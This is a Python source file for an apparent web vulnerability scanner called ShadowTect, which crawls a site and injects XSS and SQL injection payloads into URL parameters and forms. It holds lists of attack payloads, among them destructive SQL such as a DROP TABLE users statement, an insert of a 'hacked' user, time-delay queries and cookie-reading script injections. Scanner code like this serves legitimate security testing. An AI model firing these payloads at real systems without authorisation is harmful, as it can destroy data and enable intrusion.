import re
import sys
import time
import socket
import threading
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent))
from urllib.parse import urlparse, urljoin, parse_qs, urlencode
from typing import Optional, List, Dict, Any, Set
from dataclasses import dataclass, field, asdict
from enum import Enum
import json
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from app.logs.log_manager import LogManager  

# Optional imports with graceful fallbacks
try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    REQUESTS_AVAILABLE = True
except ImportError:
    REQUESTS_AVAILABLE = False
    print("[INFO] Requests module not available. HTTP features limited.")

try:
    from bs4 import BeautifulSoup
    BEAUTIFULSOUP_AVAILABLE = True
except ImportError:
    BEAUTIFULSOUP_AVAILABLE = False

# Try to import PyQt6 for UI integration
try:
    from PyQt6.QtWidgets import QApplication
    PYQT_AVAILABLE = True
except ImportError:
    PYQT_AVAILABLE = False

# ==================== ENUMS & DATA CLASSES ====================
class Severity(Enum):
    INFO = "info"
    LOW = "low"
    MEDIUM = "medium"
    HIGH = "high"
    CRITICAL = "critical"


class ScanStatus(Enum):
    PENDING = "pending"
    VALIDATING = "validating"
    CRAWLING = "crawling"
    SCANNING = "scanning"
    COMPLETED = "completed"
    FAILED = "failed"


@dataclass
class ScanResult:
    """Scan result data structure"""
    target_url: str
    status: ScanStatus
    start_time: datetime
    end_time: Optional[datetime] = None
    vulnerabilities: List[Dict] = field(default_factory=list)
    discovered_urls: List[str] = field(default_factory=list)
    statistics: Dict[str, Any] = field(default_factory=dict)
    
    def to_dict(self) -> Dict:
        """Convert to dictionary for serialization"""
        result = asdict(self)
        result['status'] = self.status.value
        result['start_time'] = self.start_time.isoformat()
        if self.end_time:
            result['end_time'] = self.end_time.isoformat()
        return result


# ==================== URL VALIDATOR ====================
class URLValidator:
    """Validates URLs before scanning"""
    
    def __init__(self, timeout: int = 10):
        self.timeout = timeout
        self._session = None
        self.logger = LogManager()
        
    @property
    def session(self):
        """Lazy session creation"""
        if self._session is None and REQUESTS_AVAILABLE:
            self._session = requests.Session()
            self._session.headers.update({
                "User-Agent": "Mozilla/5.0 (ShadowTect/1.0)",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            })
            self._session.verify = False
        return self._session
    
    def validate_format(self, url: str) -> Dict[str, Any]:
        """Validate URL format"""
        url = url.strip()
        result = {
            "valid": False,
            "reason": "",
            "url": url
        }
        
        if not url:
            result["reason"] = "URL cannot be empty"
            return result
        
        pattern = r'^https?://'
        pattern += r'(?:(?:[A-Z0-9](?:[A-Z0-9-]{0,61}[A-Z0-9])?\.)+[A-Z]{2,6}\.?|'
        pattern += r'localhost|'
        pattern += r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})'
        pattern += r'(?::\d+)?'
        pattern += r'(?:/?|[/?]\S+)?$'
        
        if not re.match(pattern, url, re.IGNORECASE):
            result["reason"] = "Invalid URL format"
            return result
        
        try:
            parsed = urlparse(url)
            if parsed.scheme not in ["http", "https"]:
                result["reason"] = f"Unsupported scheme: {parsed.scheme}"
                return result
            
            if not parsed.netloc:
                result["reason"] = "Missing hostname"
                return result
            
            result["parsed"] = {
                "scheme": parsed.scheme,
                "hostname": parsed.hostname,
                "port": parsed.port,
                "path": parsed.path,
                "query": parsed.query,
                "fragment": parsed.fragment
            }
            
        except Exception as e:
            result["reason"] = f"URL parsing error: {str(e)}"
            return result
        
        result["valid"] = True
        result["reason"] = "URL format is valid"
        return result
    
    def is_safe_target(self, parsed_url: Dict) -> bool:
        """Check if target is safe to scan"""
        hostname = parsed_url.get("hostname", "").lower()

        # Allow localhost for local testing (e.g. DVWA)
        if hostname in ("localhost", "127.0.0.1"):
            return True
        
        blocked = {
            "0.0.0.0", "::1",
            "local", "host", "broadcasthost"
        }
        
        if hostname in blocked:
            return False
        
        if re.match(r'^192\.168\.', hostname):
            return False
        if re.match(r'^10\.', hostname):
            return False
        if re.match(r'^172\.(1[6-9]|2[0-9]|3[0-1])\.', hostname):
            return False
        if re.match(r'^127\.', hostname):
            return False
        if re.match(r'^169\.254\.', hostname):
            return False
        
        return True
    
    def check_reachability(self, url: str) -> Dict[str, Any]:
        """Check if URL is reachable"""
        if not REQUESTS_AVAILABLE:
            return {"reachable": True, "reason": "Skipped (requests not available)"}
        
        try:
            session = self.session
            if session is None:
                return {"reachable": False, "reason": "HTTP client not available"}
            
            response = session.head(
                url, 
                timeout=self.timeout,
                allow_redirects=True
            )
            
            return {
                "reachable": response.status_code < 400,
                "status_code": response.status_code,
                "headers": dict(response.headers)
            }
        except requests.exceptions.Timeout:
            return {"reachable": False, "reason": "Connection timeout"}
        except requests.exceptions.ConnectionError:
            return {"reachable": False, "reason": "Connection refused"}
        except Exception as e:
            return {"reachable": False, "reason": str(e)}
    
    def validate(self, url: str, check_reachable: bool = True) -> Dict[str, Any]:
        """Complete URL validation"""
        result = self.validate_format(url)
        
        if not result["valid"]:
            self.logger.log_warning(f"URL validation failed: {result['reason']}")
            return result
        
        if not self.is_safe_target(result.get("parsed", {})):
            result["valid"] = False
            result["reason"] = "Target is not safe for scanning (localhost/private IP)"
            self.logger.log_warning(f"Unsafe target detected: {url}")
            return result
        
        if check_reachable:
            reachability = self.check_reachability(url)
            result["reachability"] = reachability
            
            if not reachability.get("reachable", True):
                result["valid"] = False
                result["reason"] = f"Target not reachable: {reachability.get('reason', 'Unknown')}"
                self.logger.log_error(f"Target unreachable: {url} - {reachability.get('reason', 'Unknown')}")
                return result
        
        result["valid"] = True
        result["reason"] = "URL is valid and safe for scanning"
        self.logger.log_info(f"URL validation successful: {url}")
        return result


# ==================== WEB CRAWLER ====================
class WebCrawler:
    """Discovers URLs on target website"""
    
    def __init__(self, base_url: str, max_pages: int = 50, delay: float = 0.5):
        self.base_url = base_url.rstrip('/')
        self.max_pages = max_pages
        self.delay = delay
        
        self.visited_urls: Set[str] = set()
        self.discovered_urls: Set[str] = set()
        self.queue: List[str] = [self.base_url]
        self.logger = LogManager()
        self.progress_callback = None
        self.should_process_events = PYQT_AVAILABLE
        
        self.stats = {
            "total_requests": 0,
            "successful_requests": 0,
            "failed_requests": 0,
            "start_time": None,
            "end_time": None,
        }
    
    def set_progress_callback(self, callback):
        """Set callback for progress updates"""
        self.progress_callback = callback
    
    def is_same_domain(self, url: str) -> bool:
        """Check if URL is in same domain"""
        try:
            base_domain = urlparse(self.base_url).netloc
            target_domain = urlparse(url).netloc
            return not target_domain or base_domain == target_domain
        except:
            return False
    
    def extract_links_simple(self, html: str, base_url: str) -> List[str]:
        """Extract links using regex (no BeautifulSoup required)"""
        links = set()
        
        href_pattern = r'href=["\']([^"\']+)["\']'
        for match in re.finditer(href_pattern, html, re.IGNORECASE):
            href = match.group(1).strip()
            if href and not href.startswith(('#', 'javascript:', 'mailto:', 'tel:')):
                absolute_url = urljoin(base_url, href)
                if self.is_same_domain(absolute_url):
                    links.add(absolute_url)
        
        src_pattern = r'src=["\']([^"\']+)["\']'
        for match in re.finditer(src_pattern, html, re.IGNORECASE):
            src = match.group(1).strip()
            if src:
                absolute_url = urljoin(base_url, src)
                if self.is_same_domain(absolute_url):
                    links.add(absolute_url)
        
        return list(links)
    
    def extract_links_beautifulsoup(self, html: str, base_url: str) -> List[str]:
        """Extract links using BeautifulSoup (if available)"""
        if not BEAUTIFULSOUP_AVAILABLE:
            return self.extract_links_simple(html, base_url)
        
        try:
            soup = BeautifulSoup(html, 'html.parser')
            links = set()
            
            for tag in soup.find_all(['a', 'link', 'img', 'script', 'iframe'], 
                                    href=True, limit=100):
                href = tag.get('href', '')
                if href:
                    href = str(href).strip()
                    if href and not href.startswith(('#', 'javascript:', 'mailto:', 'tel:')):
                        absolute_url = urljoin(base_url, href)
                        if self.is_same_domain(absolute_url):
                            links.add(absolute_url)
            
            for tag in soup.find_all(['img', 'script', 'iframe', 'source'], 
                                    src=True, limit=100):
                src = tag.get('src', '')
                if src:
                    src = str(src).strip()
                    if src:
                        absolute_url = urljoin(base_url, src)
                        if self.is_same_domain(absolute_url):
                            links.add(absolute_url)
            
            return list(links)
        except Exception as e:
            self.logger.log_warning(f"BeautifulSoup parsing failed: {e}")
            return self.extract_links_simple(html, base_url)
    
    def fetch_page(self, url: str) -> Optional[Dict]:
        """Fetch a single page with timeout"""
        if not REQUESTS_AVAILABLE:
            return None
        
        self.stats["total_requests"] += 1
        
        try:
            session = requests.Session()
            session.headers.update({
                "User-Agent": "Mozilla/5.0 (ShadowTect/1.0)",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            })
            session.verify = False
            
            response = session.get(url, timeout=10, allow_redirects=True)
            
            if response.status_code >= 400:
                self.stats["failed_requests"] += 1
                self.logger.log_warning(f"Failed to fetch {url}: HTTP {response.status_code}")
                return None
            
            self.stats["successful_requests"] += 1
            
            return {
                "url": url,
                "status_code": response.status_code,
                "content_type": response.headers.get('content-type', ''),
                "html": response.text,
                "headers": dict(response.headers)
            }
        except requests.exceptions.Timeout:
            self.stats["failed_requests"] += 1
            self.logger.log_error(f"Timeout fetching {url}")
            return None
        except Exception as e:
            self.stats["failed_requests"] += 1
            self.logger.log_error(f"Error fetching {url}: {str(e)}")
            return None
    
    def crawl(self) -> Dict[str, Any]:
        """Main crawl method"""
        self.logger.log_info(f"Starting crawl of: {self.base_url}")
        print(f"[CRAWLER] Starting crawl of: {self.base_url}")
        print(f"[CRAWLER] Max pages: {self.max_pages}")
        
        self.stats["start_time"] = time.time()
        page_count = 0
        
        while self.queue and len(self.visited_urls) < self.max_pages:
            page_count += 1
            if page_count % 3 == 0 and PYQT_AVAILABLE:
                try:
                    QApplication.processEvents()
                except:
                    pass
            
            current_url = self.queue.pop(0)
            
            if current_url in self.visited_urls:
                continue
            
            print(f"[CRAWLER] Processing: {current_url}")
            self.logger.log_info(f"Crawling: {current_url}")
            
            self.visited_urls.add(current_url)
            self.discovered_urls.add(current_url)
            
            page_data = self.fetch_page(current_url)
            
            if page_data and page_data.get("html"):
                if BEAUTIFULSOUP_AVAILABLE:
                    links = self.extract_links_beautifulsoup(page_data["html"], current_url)
                else:
                    links = self.extract_links_simple(page_data["html"], current_url)
                
                for link in links:
                    if (link not in self.visited_urls and 
                        link not in self.queue and
                        self.is_same_domain(link)):
                        self.queue.append(link)
                        self.discovered_urls.add(link)
                
                self.logger.log_info(f"Found {len(links)} links on {current_url}")
                print(f"[CRAWLER]   Found {len(links)} links")
            
            progress = len(self.visited_urls)
            if progress % 5 == 0:
                print(f"[CRAWLER] Progress: {progress}/{self.max_pages}")
            
            time.sleep(self.delay)
        
        self.stats["end_time"] = time.time()
        self.stats["total_time"] = self.stats["end_time"] - self.stats["start_time"]
        
        results = {
            "base_url": self.base_url,
            "discovered_urls": list(self.discovered_urls),
            "visited_urls": list(self.visited_urls),
            "total_discovered": len(self.discovered_urls),
            "total_visited": len(self.visited_urls),
            "stats": self.stats.copy()
        }
        
        self.logger.log_info(f"Crawl completed. Total URLs discovered: {len(self.discovered_urls)}")
        print(f"[CRAWLER] Crawl completed!")
        print(f"[CRAWLER] Total URLs discovered: {len(self.discovered_urls)}")
        
        return results


# ==================== VULNERABILITY SCANNER ====================
class VulnerabilityScanner:
    """Active vulnerability scanner with payload injection"""

    def __init__(self):
        self.logger = LogManager()
        self.payloads = self._load_payloads()
        self.sql_error_patterns = [
            "sql syntax",
            "mysql_fetch",
            "ORA-",
            "syntax error",
            "unclosed quotation mark",
            "warning: mysql",
            "mysqli",
            "pg_query",
            "fatal error"
        ]
        self.time_based_payloads = [
            "' OR SLEEP(5)--",
            "\" OR SLEEP(5)--",
            "'; WAITFOR DELAY '0:0:5'--"
        ]
        self.session = self._create_session()

    def _create_session(self):
        """Create a reusable session with timeout"""
        if not REQUESTS_AVAILABLE:
            return None
        
        session = requests.Session()
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
        })
        session.verify = False
        return session

    def _load_payloads(self) -> Dict[str, List[str]]:
        """Load all payloads - ALL PAYLOADS PRESERVED"""
        return {
            "xss": [
                "<script>alert('XSS')</script>",
                "\"><script>alert('XSS')</script>",
                "<img src=x onerror=alert(1)>",
                "<script>alert(1)</script>",
                "<script>alert('XSS')</script>",
                "<script>alert(document.cookie)</script>",
                "<SCRIPT>alert('XSS')</SCRIPT>",
                "<img src=x onerror=alert(1)>",
                "<img src=x onerror=alert('XSS')>",
                "<img src=\"javascript:alert(1)\">",
                "<img src=1 href=1 onerror=\"javascript:alert(1)\">",
                "<svg onload=alert(1)>",
                "<svg/onload=alert(1)>",
                "<svg onload=alert('XSS')>",
                "<svg><script>alert(1)</script></svg>",
                "<body onload=alert(1)>",
                "<input onfocus=alert(1) autofocus>",
                "<select onchange=alert(1)><option>1</option></select>",
                "<textarea onfocus=alert(1) autofocus>",
                "<keygen onfocus=alert(1) autofocus>",
                "<video><source onerror=alert(1)>",
                "<scr<script>ipt>alert(1)</scr</script>ipt>",
                "<ScRiPt>alert(1)</ScRiPt>",
                "%3Cscript%3Ealert(1)%3C/script%3E",
                "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
                "<script>alert(String.fromCharCode(88,83,83))</script>",
                "javascript:alert(1)",
                "<a href=javascript:alert(1)>click</a>",
                "<a href=\"javascript:alert('XSS')\">click</a>",
                "<div style=\"width:expression(alert(1))\">",
                "<iframe src=javascript:alert(1)>",
                "<iframe src=\"data:text/html,<script>alert(1)</script>\">",
                "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
            ],
            "sqli": [
                "'",
                "''",
                "`",
                "\"",
                "' OR '1'='1",
                "' OR 1=1--",
                "' OR 1=1#",
                "' OR 1=1/*",
                "') OR ('1'='1",
                "' UNION SELECT NULL--",
                "' UNION SELECT NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL--",
                "' UNION ALL SELECT NULL--",
                "' AND EXTRACTVALUE(1, CONCAT(0x7e, VERSION()))--",
                "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(VERSION(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
                "1' AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT(0x7e,(SELECT VERSION()),0x7e,0x41))s), 8446744073709551610, 8446744073709551610)))--",
                "' AND 1=1--",
                "' AND 1=2--",
                "' AND 'x'='x",
                "' AND 'x'='y",
                "1 AND 1=1",
                "1 AND 1=2",
                "'; WAITFOR DELAY '0:0:5'--",
                "' AND SLEEP(5)--",
                "' AND SLEEP(5)#",
                "'; SELECT SLEEP(5)--",
                "1; WAITFOR DELAY '0:0:5'--",
                "'; DROP TABLE users--",
                "'; INSERT INTO users VALUES('hacked','hacked')--",
                "admin'--",
                "admin'#",
                "' OR 1=1 LIMIT 1--",
                "') OR 1=1--",
                "' OR 'x'='x'--",
                "1' OR '1'='1'--",
            ]
        }

    def _extract_parameter_name(self, query_string: str) -> str:
        """Extract parameter name from query string"""
        if not query_string:
            return ""
        
        parsed = parse_qs(query_string)
        if parsed:
            return list(parsed.keys())[0]
        
        match = re.search(r'([^&=]+)=', query_string)
        if match:
            return match.group(1)
        
        return ""

    def _send_request(self, url: str) -> Optional[requests.Response]:
        if not self.session:
            return None
        
        try:
            return self.session.get(url, timeout=8)
        except requests.exceptions.Timeout:
            self.logger.log_error(f"Request timeout for {url}")
            return None
        except Exception as e:
            self.logger.log_error(f"Request failed for {url}: {str(e)}")
            return None

    def _test_xss(self, base_url: str) -> List[Dict[str, Any]]:
        vulnerabilities = []

        if "?" not in base_url:
            return vulnerabilities

        parsed = urlparse(base_url)
        query = parsed.query
        param_name = self._extract_parameter_name(query)

        for payload in self.payloads["xss"]:
            if not self.session:
                break

            injected_query = re.sub(r'=[^&]*', '=' + re.escape(payload), query)
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{injected_query}"

            response = self._send_request(test_url)
            if response and payload in response.text:
                self.logger.log_warning(f"XSS vulnerability found at {test_url}")
                vulnerabilities.append({
                    "vulnerability_type": "reflected_xss",
                    "type": "reflected_xss",
                    "severity": Severity.HIGH.value,
                    "description": "Reflected XSS vulnerability detected",
                    "url": test_url,
                    "confidence": "high",
                    "parameter": param_name,
                    "payload": payload
                })
            
            time.sleep(0.1)

        return vulnerabilities

    def _test_sqli(self, base_url: str) -> List[Dict[str, Any]]:
        vulnerabilities = []

        if "?" not in base_url:
            return vulnerabilities

        parsed = urlparse(base_url)
        query = parsed.query
        param_name = self._extract_parameter_name(query)

        for payload in self.payloads["sqli"]:
            if not self.session:
                break

            injected_query = re.sub(r'=[^&]*', '=' + re.escape(payload), query)
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{injected_query}"

            response = self._send_request(test_url)
            if response:
                body = response.text.lower()
                for pattern in self.sql_error_patterns:
                    if pattern in body:
                        self.logger.log_warning(f"SQL injection vulnerability found at {test_url}")
                        vulnerabilities.append({
                            "vulnerability_type": "sql_injection",
                            "type": "sql_injection",
                            "severity": Severity.CRITICAL.value,
                            "description": "SQL error message detected in response",
                            "url": test_url,
                            "confidence": "medium",
                            "parameter": param_name,
                            "payload": payload
                        })
                        break
            
            time.sleep(0.1)

        return vulnerabilities

    def _test_forms(self, base_url: str) -> List[Dict[str, Any]]:
        """Extract and test HTML forms for SQLi and XSS"""
        vulnerabilities = []

        if not BEAUTIFULSOUP_AVAILABLE or not self.session:
            return vulnerabilities

        response = self._send_request(base_url)
        if not response:
            return vulnerabilities

        try:
            soup = BeautifulSoup(response.text, "html.parser")
            forms = soup.find_all("form")

            for form in forms:
                action = form.get("action", "")
                method = form.get("method", "get").lower()
                action_url = urljoin(base_url, action) if action else base_url

                form_data = {}
                for inp in form.find_all("input"):
                    name = inp.get("name")
                    if name:
                        form_data[name] = inp.get("value", "test")

                if not form_data:
                    continue

                param_names = ", ".join(form_data.keys())

                # Test XSS payloads
                for payload in self.payloads["xss"]:
                    test_data = {k: payload for k in form_data}
                    try:
                        if method == "post":
                            resp = self.session.post(action_url, data=test_data, timeout=8, verify=False)
                        else:
                            resp = self.session.get(action_url, params=test_data, timeout=8, verify=False)

                        if resp and payload in resp.text:
                            self.logger.log_warning(f"XSS in form at {action_url}")
                            vulnerabilities.append({
                                "vulnerability_type": "reflected_xss",
                                "type": "reflected_xss",
                                "severity": Severity.HIGH.value,
                                "description": f"Reflected XSS vulnerability in form at {action_url}",
                                "url": action_url,
                                "confidence": "high",
                                "parameter": param_names,
                                "payload": payload
                            })
                            break
                    except Exception as e:
                        self.logger.log_error(f"Form XSS test failed: {str(e)}")

                    time.sleep(0.1)

                # Test SQLi payloads
                for payload in self.payloads["sqli"]:
                    test_data = {k: payload for k in form_data}
                    try:
                        if method == "post":
                            resp = self.session.post(action_url, data=test_data, timeout=8, verify=False)
                        else:
                            resp = self.session.get(action_url, params=test_data, timeout=8, verify=False)

                        if resp:
                            body = resp.text.lower()
                            for pattern in self.sql_error_patterns:
                                if pattern in body:
                                    self.logger.log_warning(f"SQLi in form at {action_url}")
                                    vulnerabilities.append({
                                        "vulnerability_type": "sql_injection",
                                        "type": "sql_injection",
                                        "severity": Severity.CRITICAL.value,
                                        "description": f"SQL injection vulnerability in form at {action_url}",
                                        "url": action_url,
                                        "confidence": "medium",
                                        "parameter": param_names,
                                        "payload": payload
                                    })
                                    break
                    except Exception as e:
                        self.logger.log_error(f"Form SQLi test failed: {str(e)}")

                    time.sleep(0.1)

        except Exception as e:
            self.logger.log_error(f"Form testing failed for {base_url}: {str(e)}")

        return vulnerabilities

    def test_url(self, url: str) -> List[Dict[str, Any]]:
        vulnerabilities = []
        self.logger.log_info(f"Testing URL: {url}")

        # Extract parameter for better reporting
        parameter = ""
        if "?" in url:
            parsed = urlparse(url)
            query = parsed.query
            parameter = self._extract_parameter_name(query)

        # Passive checks - Admin panel discovery
        if any(pattern in url.lower() for pattern in ['/admin', '/wp-admin', '/administrator', '/backend']):
            self.logger.log_info(f"Admin panel discovered at {url}")
            vulnerabilities.append({
                "vulnerability_type": "admin_panel",
                "type": "admin_panel",
                "severity": Severity.INFO.value,
                "description": "Admin panel discovered",
                "url": url,
                "confidence": "medium",
                "parameter": parameter
            })
        
        # Login page detection
        if any(pattern in url.lower() for pattern in ['/login', '/signin', '/auth', '/authenticate']):
            self.logger.log_info(f"Login page discovered at {url}")
            vulnerabilities.append({
                "vulnerability_type": "login_page",
                "type": "login_page",
                "severity": Severity.INFO.value,
                "description": "Login page discovered",
                "url": url,
                "confidence": "high",
                "parameter": parameter
            })
        
        # Sensitive file detection
        sensitive_extensions = ['.sql', '.bak', '.old', '.tar', '.gz', '.zip', '.log', '.env', '.config']
        if any(url.lower().endswith(ext) for ext in sensitive_extensions):
            vulnerabilities.append({
                "vulnerability_type": "sensitive_file",
                "type": "sensitive_file",
                "severity": Severity.MEDIUM.value,
                "description": "Sensitive file extension detected",
                "url": url,
                "confidence": "medium",
                "parameter": ""
            })

        # Parameter analysis for potential vulnerabilities
        if "?" in url:
            # Potential SQLi parameter patterns
            sqli_params = ['id=', 'user=', 'query=', 'search=', 'q=', 'name=', 'page=']
            for param in sqli_params:
                if param in url.lower():
                    vulnerabilities.append({
                        "vulnerability_type": "potential_sqli",
                        "type": "potential_sqli",
                        "severity": Severity.MEDIUM.value,
                        "description": f"Parameter may be vulnerable to SQL injection: {param}",
                        "url": url,
                        "confidence": "low",
                        "parameter": parameter
                    })
                    break
            
            # Potential XSS parameter patterns
            xss_params = ['q=', 'search=', 'query=', 'term=', 'name=', 'message=', 'comment=']
            for param in xss_params:
                if param in url.lower():
                    vulnerabilities.append({
                        "vulnerability_type": "potential_xss",
                        "type": "potential_xss",
                        "severity": Severity.MEDIUM.value,
                        "description": f"Parameter may be vulnerable to XSS: {param}",
                        "url": url,
                        "confidence": "low",
                        "parameter": parameter
                    })
                    break

        # Active tests
        vulnerabilities.extend(self._test_xss(url))
        vulnerabilities.extend(self._test_sqli(url))
        vulnerabilities.extend(self._test_forms(url))

        if vulnerabilities:
            self.logger.log_warning(f"Found {len(vulnerabilities)} vulnerabilities in {url}")
        
        return vulnerabilities
    

# ==================== MAIN SCANNER ENGINE ====================
class ScannerEngine:
    """Main scanner engine that coordinates everything"""
    
    def __init__(self, target_url: str, max_pages: int = 30, delay: float = 0.5):
        self.target_url = target_url
        self.max_pages = max_pages
        self.delay = delay
        self.logger = LogManager()
        self.progress_callback = None
        
        self.validator = URLValidator()
        self.crawler: Optional[WebCrawler] = None
        self.vuln_scanner = VulnerabilityScanner()
        
        self.scan_result: Optional[ScanResult] = None
        self._stop_event = threading.Event()
    
    def set_progress_callback(self, callback):
        """Set callback for progress updates"""
        self.progress_callback = callback
        if self.crawler:
            self.crawler.set_progress_callback(callback)
    
    def _update_progress(self, percent: int, message: str):
        """Update progress via callback if available"""
        if self.progress_callback:
            try:
                self.progress_callback(percent, message)
                if PYQT_AVAILABLE:
                    QApplication.processEvents()
            except:
                pass
    
    def scan(self) -> ScanResult:
        """Perform complete scan"""
        self.logger.log_info(f"Starting scan for target: {self.target_url}")
        self._update_progress(0, "Starting scan...")
        
        self.scan_result = ScanResult(
            target_url=self.target_url,
            status=ScanStatus.VALIDATING,
            start_time=datetime.now()
        )
        
        print("\n" + "="*60)
        print(f"SHADOWTECT SCAN STARTED")
        print(f"Target: {self.target_url}")
        print("="*60)
        
        try:
            # Step 1: Validate target
            print("\n[1/3] 🔍 Validating target URL...")
            self.scan_result.status = ScanStatus.VALIDATING
            self.logger.log_info("Step 1: Validating target URL")
            self._update_progress(5, "Validating target URL...")
            
            validation = self.validator.validate(self.target_url)
            if not validation["valid"]:
                self.scan_result.status = ScanStatus.FAILED
                self.scan_result.statistics["validation_error"] = validation["reason"]
                error_msg = f"Validation failed: {validation['reason']}"
                print(f"[VALIDATION] ❌ Failed: {validation['reason']}")
                self.logger.log_error(error_msg)
                self._update_progress(100, "Validation failed")
                return self.scan_result
            
            print("[VALIDATION] ✅ Target is valid")
            self.logger.log_info("Target validation successful")
            self._update_progress(10, "Target validated")
            
            # Step 2: Crawl website
            print("\n[2/3] 🕸️  Crawling website...")
            self.scan_result.status = ScanStatus.CRAWLING
            self.logger.log_info("Step 2: Starting web crawl")
            self._update_progress(15, "Crawling website...")
            
            self.crawler = WebCrawler(
                base_url=self.target_url,
                max_pages=self.max_pages,
                delay=self.delay
            )
            self.crawler.set_progress_callback(self.progress_callback)
            
            crawl_results = self.crawler.crawl()
            self.scan_result.discovered_urls = crawl_results.get("discovered_urls", [])
            self.scan_result.statistics["crawl_stats"] = crawl_results.get("stats", {})
            
            print(f"[CRAWL] ✅ Found {len(self.scan_result.discovered_urls)} URLs")
            self.logger.log_info(f"Crawl completed. Found {len(self.scan_result.discovered_urls)} URLs")
            self._update_progress(40, f"Found {len(self.scan_result.discovered_urls)} URLs")
            
            # Step 3: Scan for vulnerabilities
            print("\n[3/3] 🛡️  Scanning for vulnerabilities...")
            self.scan_result.status = ScanStatus.SCANNING
            self.logger.log_info("Step 3: Starting vulnerability scan")
            
            all_vulnerabilities = []
            urls_to_scan = self.scan_result.discovered_urls[:50]
            
            for i, url in enumerate(urls_to_scan, 1):
                if self._stop_event.is_set():
                    self.logger.log_info(f"Scan stopped by user at URL {i}/{len(urls_to_scan)}")
                    self._update_progress(100, "Scan stopped")
                    break
                
                progress = 40 + int((i / len(urls_to_scan)) * 50)
                self._update_progress(progress, f"Testing URL {i}/{len(urls_to_scan)}")
                
                print(f"[SCAN] Testing URL {i}/{len(urls_to_scan)}: {url[:60]}...")
                vulnerabilities = self.vuln_scanner.test_url(url)
                all_vulnerabilities.extend(vulnerabilities)
                
                time.sleep(0.05)
                
                if i % 5 == 0 and PYQT_AVAILABLE:
                    try:
                        QApplication.processEvents()
                    except:
                        pass
            
            self.scan_result.vulnerabilities = all_vulnerabilities
            
            self.scan_result.statistics.update({
                "urls_scanned": len(urls_to_scan),
                "vulnerabilities_found": len(all_vulnerabilities),
                "severity_counts": self._count_by_severity(all_vulnerabilities)
            })
            
            self.scan_result.status = ScanStatus.COMPLETED
            self.scan_result.end_time = datetime.now()
            
            scan_duration = (self.scan_result.end_time - self.scan_result.start_time).total_seconds()
            
            print("\n" + "="*60)
            print(f"SCAN COMPLETED")
            print("="*60)
            print(f"Target: {self.target_url}")
            print(f"Duration: {scan_duration:.2f} seconds")
            print(f"URLs discovered: {len(self.scan_result.discovered_urls)}")
            print(f"Vulnerabilities found: {len(all_vulnerabilities)}")
            print("="*60)
            
            self.logger.log_info(f"Scan completed for {self.target_url}")
            self.logger.log_info(f"Duration: {scan_duration:.2f}s, URLs: {len(self.scan_result.discovered_urls)}, Vulns: {len(all_vulnerabilities)}")
            self._update_progress(100, "Scan completed")
            
            return self.scan_result
            
        except Exception as e:
            self.scan_result.status = ScanStatus.FAILED
            self.scan_result.statistics["error"] = str(e)
            error_msg = f"Scan failed: {e}"
            print(f"\n[ERROR] {error_msg}")
            self.logger.log_error(error_msg)
            self._update_progress(100, f"Scan failed: {str(e)[:50]}")
            return self.scan_result
    
    def stop_scan(self):
        """Stop the current scan"""
        self.logger.log_info("Stop requested for current scan")
        self._stop_event.set()
        if self.crawler:
            pass
    
    def _count_by_severity(self, vulnerabilities: List[Dict]) -> Dict[str, int]:
        """Count vulnerabilities by severity"""
        counts = {severity.value: 0 for severity in Severity}
        for vuln in vulnerabilities:
            severity = vuln.get("severity", Severity.INFO.value)
            if severity in counts:
                counts[severity] += 1
        return counts
    
    def get_summary(self) -> Dict[str, Any]:
        """Get scan summary"""
        if not self.scan_result:
            return {"status": "no_scan_performed"}
        
        return {
            "target": self.target_url,
            "status": self.scan_result.status.value,
            "urls_found": len(self.scan_result.discovered_urls),
            "vulnerabilities_found": len(self.scan_result.vulnerabilities),
            "start_time": self.scan_result.start_time.isoformat(),
            "end_time": self.scan_result.end_time.isoformat() if self.scan_result.end_time else None,
            "duration": (self.scan_result.end_time - self.scan_result.start_time).total_seconds() 
                       if self.scan_result.end_time else None,
        }
    
    def export_results(self, format: str = "dict") -> Any:
        """Export results in specified format"""
        if not self.scan_result:
            return None
        
        if format == "dict":
            return self.scan_result.to_dict()
        elif format == "json":
            return json.dumps(self.scan_result.to_dict(), indent=2)
        else:
            return self.scan_result.to_dict()


# ==================== COMMAND LINE INTERFACE ====================
def run_cli_scan():
    """Run scanner from command line"""
    import argparse
    
    logger = LogManager()
    logger.log_info("CLI scanner started")
    
    parser = argparse.ArgumentParser(description="ShadowTect Web Vulnerability Scanner")
    parser.add_argument("target", nargs="?", help="Target URL to scan")
    parser.add_argument("--max-pages", type=int, default=30, help="Maximum pages to crawl")
    parser.add_argument("--output", help="Output file for results (JSON)")
    parser.add_argument("--test", action="store_true", help="Run test scan on example.com")
    
    args = parser.parse_args()
    
    if args.test:
        target = "http://testphp.vulnweb.com"
        print(f"[TEST] Using test target: {target}")
        logger.log_info(f"Test mode enabled, using target: {target}")
    elif args.target:
        target = args.target
    else:
        target = input("Enter target URL: ").strip()
    
    if not target:
        print("Error: No target URL provided")
        logger.log_error("No target URL provided")
        return
    
    scanner = ScannerEngine(
        target_url=target,
        max_pages=args.max_pages,
        delay=0.3
    )
    
    result = scanner.scan()
    
    if result.status == ScanStatus.COMPLETED:
        print("\n VULNERABILITY SUMMARY:")
        print("-" * 40)
        
